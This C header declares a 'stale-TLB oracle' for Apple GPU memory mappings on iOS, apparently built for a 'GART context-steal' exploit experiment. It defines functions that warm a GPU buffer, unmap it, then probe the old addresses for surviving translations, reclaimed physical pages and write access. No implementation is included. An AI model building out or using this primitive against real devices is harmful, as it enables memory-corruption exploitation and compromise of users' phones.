// stale_tlb_oracle.h
// High-precision stale-TLB / stale-mapping oracle for T8150 SPTM UAT (iOS 27.0 24A437).
//
// Usage model (two-stage, designed for the GART context-steal experiment):
//   Stage A (BEFORE unmap, while mapping is known-good):
//     STaleOracleConfig cfg = STO_DefaultConfig();
//     cfg.gartHold   = some retained object from target GART/queue (keeps identity, optional);
//     cfg.victimBytes = 65536;  // 4 pages x 16KB
//     uint64_t victimVA = 0;
//     void* tok = STO_BeginTrial(&cfg, &victimVA);
//     // -> Allocates a Metal buffer on the target queue (or default queue), warms GPU cache/TLB
//     //    by writing warm values via declared useResource, verifies readback == 100% warm.
//     // -> Returns opaque token holding references to resources so they stay warm/resident.
//
//     Caller then releases the buffer / calls selector 9 / IOUAT unmap via STO_ReleaseVictim(tok)
//     (or unmaps manually through its own path while token keeps only VA + canary values).
//
//   Stage B (AFTER unmap, e.g. when old_gart context_id == 0xffff):
//     STO_ProbeResult r = STO_ProbeAfterUnmap(tok);
//     // -> Read-only probe with short timeout (no blind writes!):
//     //    unmapped VAs read as all-zero on AGX (empirically verified).
//     //    If stale TLB translation survived, read-back returns the warm values instead of 0!
//     //    Only for pages proven to read our expected warm value does it optionally do a
//     //    guarded write-readback (cfg.enableGuardedWrite) to prove write access too.
//     //    Additionally caller can pass reclaim markers (STO_SetMmapReclaim) to detect cross-VA
//     //    stale physical page aliasing (V_old -> new physical page owned by another allocation).
//
//   Finish:
//     STO_EndTrial(tok);   // destroys PSOs/buffers refs safely, frees mmap sprays, purges reclaim buffers.

#ifndef STALE_TLB_ORACLE_H
#define STALE_TLB_ORACLE_H

#include <stdint.h>
#include <stdbool.h>

#ifdef __cplusplus
extern "C" {
#endif

typedef struct STO_Config {
    uint32_t victimBytes;          // default 65536 (must be multiple of 16384, >= 16384, <= 16MB)
    uint32_t probeTimeoutMs;       // default 250 ms per CB (never blocks forever)
    uint32_t useQueueVA;           // 1: probe via target queue (GART under test); 0: probe via independent oracle queue
    uint32_t enableGuardedWrite;   // 1: after read-only probe, write-probe ONLY pages that read expected warm value
    uint32_t mmapReclaimCount;     // >0: mmap N regions of victimBytes after release, write unique canaries, check if V reads them
    uint32_t mmapReclaimMBPerBlock;// default 0 = uses victimBytes
} STO_Config;

typedef struct STO_ProbeResult {
    int      completed;            // 1 if probe CB completed within timeout, 0 on timeout/fault
    uint64_t cbStatus;             // MTLCommandBufferStatus raw value (4 = Completed, 5 = Error, etc.)
    uint32_t totalPages;           // number of 16KB pages probed

    // Read-only probe of old VA (what is sitting at old VA right now?)
    uint32_t readWarmPages;        // slots reading exact pre-unmap warm value -> STALE MAPPING ALIVE!
    uint32_t readZeroPages;        // slots reading 0 (normal unmapped behavior on AGX)
    uint32_t readMmapCanaryPages;  // slots reading our CPU mmap canary (physical page was reclaimed by CPU mmap)
    uint32_t readOtherPages;       // slots reading something else (never written blindly)

    // Guarded write result (only runs on pages counted in readWarmPages or readMmapCanaryPages)
    uint32_t guardWriteAttempted;  // number of slots written
    uint32_t guardWriteVerified;   // slots whose new value was subsequently read back via old VA

    // Verdict summary
    int      staleSuspected;       // readWarmPages > 0  (stale TLB at old VA!) OR guardWriteVerified > 0 with reclaim hit
    int      crossPageSuspected;   // readMmapCanaryPages > 0 (old VA maps to physical page now owned by our mmap!)
} STO_ProbeResult;

STO_Config STO_DefaultConfig(void);

// Begin a trial: allocates victim on chosen queue, warms via GPU atomic store + useResource,
// verifies pre-unmap read via probe path. Returns opaque token (NULL on failure).
// targetQueue: an MTLCommandQueue* (bridged void*) belonging to the GART under test (may be NULL to create own).
//              Note: with targetQueue != NULL, cfg.useQueueVA controls whether probe CB is committed to targetQueue
//              (tests old GART's context MMU/TLB!) or a fresh queue in the same process.
void* STO_BeginTrial(const STO_Config *cfg, void *targetQueue, uint64_t *outVictimVA);

// Optional: sets the MTLBuffer to release when STO_ReleaseVictim is called, or does release internally.
// STO_BeginTrial allocates the victim internally and keeps it in the token; call STO_ReleaseVictim to release it
// (and optionally call setPurgeableState:Empty first).
void  STO_ReleaseVictim(void *token, uint32_t purgeMode); // purgeMode: 0 none, 1 Volatile, 2 Empty

// Runs read-only probe (+ guarded write if enabled) against old VA using chosen queue and rsDummy residency set
// (does NOT declare any reclaimed buffer, so only surviving translation / stale mapping can succeed).
STO_ProbeResult STO_ProbeAfterUnmap(void *token);

// Clean up token. If victim was not released, releases it too.
void  STO_EndTrial(void *token);

// Directly probe arbitrary external VA list (e.g. IOGPUResource on the target GART).
// If expectedWarmBase != 0, page i is counted as readWarmPages when it reads expectedWarmBase + i.
int STO_ReadExternalRaw(const uint64_t *vas, uint32_t count, uint32_t *outVals, void *queue, uint32_t timeoutMs);
STO_ProbeResult STO_ProbeExternalVA(const uint64_t *vas, uint32_t count, uint32_t expectedWarmBase, void *queue, uint32_t timeoutMs, uint32_t guardedWrite);

#ifdef __cplusplus
}
#endif
#endif
